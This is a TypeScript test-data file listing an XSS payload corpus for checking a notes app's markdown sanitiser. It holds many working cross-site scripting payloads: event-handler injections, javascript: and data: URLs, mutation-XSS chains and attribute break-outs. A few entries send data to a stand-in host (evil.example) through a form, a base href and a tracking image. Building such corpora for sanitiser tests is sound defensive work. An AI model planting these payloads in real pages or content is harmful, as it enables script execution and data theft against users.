/** The XSS corpus SECURITY.md talks about, as data so the test and the document cannot drift apart.
 *  Every entry is a string a note could contain: a user could paste it, a model could answer with it,
 *  or an imported backup could carry it. `lib/markdown.test.ts` renders each one through
 *  `renderMarkdown()` and inspects the result as a DOM. */
export type Payload = { name: string; note: string };

export const XSS_CORPUS: Payload[] = [
  { name: "raw script element", note: "before\n\n<script>alert(1)</script>\n\nafter" },
  { name: "img with onerror", note: '<img src="x" onerror="alert(1)">' },
  { name: "svg with onload", note: '<svg onload="alert(1)"></svg>' },
  { name: "iframe to javascript:", note: '<iframe src="javascript:alert(1)"></iframe>' },
  { name: "style element", note: "<style>body{background:url('javascript:alert(1)')}</style>" },
  { name: "form that posts elsewhere", note: '<form action="https://evil.example/steal"><input name="q"></form>' },
  { name: "object with javascript: data", note: '<object data="javascript:alert(1)"></object>' },
  { name: "base href hijack", note: '<base href="https://evil.example/">' },
  { name: "template with onerror", note: "<template><img src=x onerror=alert(1)></template>" },
  { name: "math mXSS chain", note: "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>" },
  { name: "markdown link to javascript:", note: "[click me](javascript:alert(1))" },
  { name: "html anchor to javascript:", note: '<a href="javascript:alert(1)">click me</a>' },
  { name: "vbscript link", note: "[click me](vbscript:msgbox(1))" },
  { name: "data:text/html link", note: "[click me](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)" },
  { name: "mixed-case javascript:", note: "[click me](JaVaScRiPt:alert(1))" },
  { name: "whitespace inside javascript:", note: "[click me](<java\nscript:alert(1)>)" },
  { name: "leading spaces before javascript:", note: '<a href="  javascript:alert(1)">click me</a>' },
  { name: "remote image as a data leak", note: "![leak](https://evil.example/pixel.png?note=secret)" },
  { name: "fake wikilink span with onclick", note: '<span class="wikilink" data-wiki="x" onclick="alert(1)">fake</span>' },
  { name: "script inside a wikilink target", note: "[[<script>alert(1)</script>]]" },
  { name: "onclick inside a real wikilink", note: '[[Ideas" onclick="alert(1)]]' },
  { name: "details with ontoggle", note: '<details open ontoggle="alert(1)">x</details>' },
  { name: "input with autofocus onfocus", note: '<input autofocus onfocus="alert(1)">' },
  { name: "body with onload", note: '<body onload="alert(1)">x</body>' },
  { name: "video source onerror", note: '<video><source onerror="alert(1)"></video>' },
  { name: "comment break-out", note: "<!--><script>alert(1)</script>-->" },
  { name: "style attribute with javascript: url", note: '<div style="background:url(javascript:alert(1))">x</div>' },
  { name: "image alt text closing the attribute", note: '!["><img src=x onerror=alert(1)>](x)' },
  // Code blocks and formulas are rendered by libraries now, so the corpus covers the two new surfaces:
  // a fence's contents (escaped, then highlighted) and a formula (KaTeX's own output).
  { name: "script inside a fenced code block", note: "```html\n<script>alert(1)</script>\n```" },
  { name: "img onerror inside a fenced code block", note: "```html\n<img src=x onerror=alert(1)>\n```" },
  { name: "closing tag break-out inside a fence", note: "```js\nconst a = 1;\n</code></pre><img src=x onerror=alert(1)>\n```" },
  { name: "attribute break-out through a fence language", note: '```js" onmouseover="alert(1)\nconst a = 1\n```' },
  { name: "raw html inside inline math", note: "$<img src=x onerror=alert(1)>$" },
  { name: "img inside display math", note: "$$\n\\text{<img src=x onerror=alert(1)>}\n$$" },
  { name: "href to javascript inside math", note: "$\\href{javascript:alert(1)}{click}$" },
  { name: "htmlClass inside math", note: "$\\htmlClass{evil}{x}$" },
  { name: "htmlStyle inside math", note: "$\\htmlStyle{position:fixed;inset:0}{x}$" },
  { name: "script inside a math error", note: "$\\frac{<script>alert(1)</script>}{$" },
  // Embed-shaped: the payload arrives through the embedded note, not through the parent's own text, and
  // the sanitizer's rules have to hold one level down as well.
  { name: "embed of a note whose body carries a javascript: link", note: "![[Hostile]]" },
  { name: "embed of a note that embeds itself", note: "![[Loop]]" },
  { name: "embed whose target looks like a script tag", note: "![[<script>alert(1)</script>]]" },
  { name: "embed whose heading carries a payload", note: '![[Hostile#<img src=x onerror=alert(1)>]]' },
  // A bang is not a separator: the prefix belongs to the grammar, so "wow![[Hostile]]" is an embed with
  // the word "wow" in front of it, not a link that happens to follow an exclamation mark. Surprising
  // enough to name (ADR-0022, Consequences).
  { name: "an embed directly after a word and a bang", note: "wow![[Hostile]]" },
  // Obsidian parity (ADR-0026). Each of these is a surface that takes text from the note and puts it in
  // markup: a callout's title and type, a frontmatter key and value, a footnote's label and body, a block
  // reference's name, and the two new inline spans.
  { name: "callout title carrying an image payload", note: "> [!note] <img src=x onerror=alert(1)>\n> body" },
  { name: "callout type trying to break out of its class", note: '> [!no"te onclick="alert(1)] x\n> body' },
  { name: "callout fold marker with a payload after it", note: "> [!tip]-<img src=x onerror=alert(1)>\n> body" },
  { name: "frontmatter value carrying a script", note: "---\ntitle: <script>alert(1)</script>\n---\n\nbody" },
  { name: "frontmatter key carrying a payload", note: '---\n<img src=x onerror="alert(1)">: v\n---\n\nbody' },
  { name: "frontmatter value closing the property span", note: '---\ntitle: "</span><img src=x onerror=alert(1)>"\n---\n' },
  { name: "footnote definition carrying an image payload", note: "x[^1]\n\n[^1]: <img src=x onerror=alert(1)>" },
  { name: "footnote label carrying a quote", note: 'x[^" onerror="alert(1)]\n\n[^" onerror="alert(1)]: y' },
  { name: "block reference name carrying a quote", note: 'See ((a" onmouseover="alert(1))).' },
  { name: "block anchor name carrying a quote", note: 'text ^a" onmouseover="alert(1)' },
  { name: "highlight carrying an image payload", note: "==<img src=x onerror=alert(1)>==" },
  { name: "comment carrying an image payload", note: "before %%<img src=x onerror=alert(1)>%% after" },
  // A diagram library sanitises its finished SVG through this app's sanitiser, and the hook keeps a
  // diagram's classes, styles, ids, role and aria attributes inside an <svg> only (DIAGRAM_CLASS). This is
  // that same vocabulary arriving as a note's own raw HTML, where it must still be refused: the renderer
  // escapes raw HTML as text and forbids <svg>, so there is nothing for the bargain to apply to.
  { name: "svg carrying a diagram's vocabulary in a note's own HTML", note: '<svg class="nodeLabel" style="fill:red" role="img" aria-label="Start" data-x="1"><rect class="node" style="fill:#f00"></rect></svg>' },
];
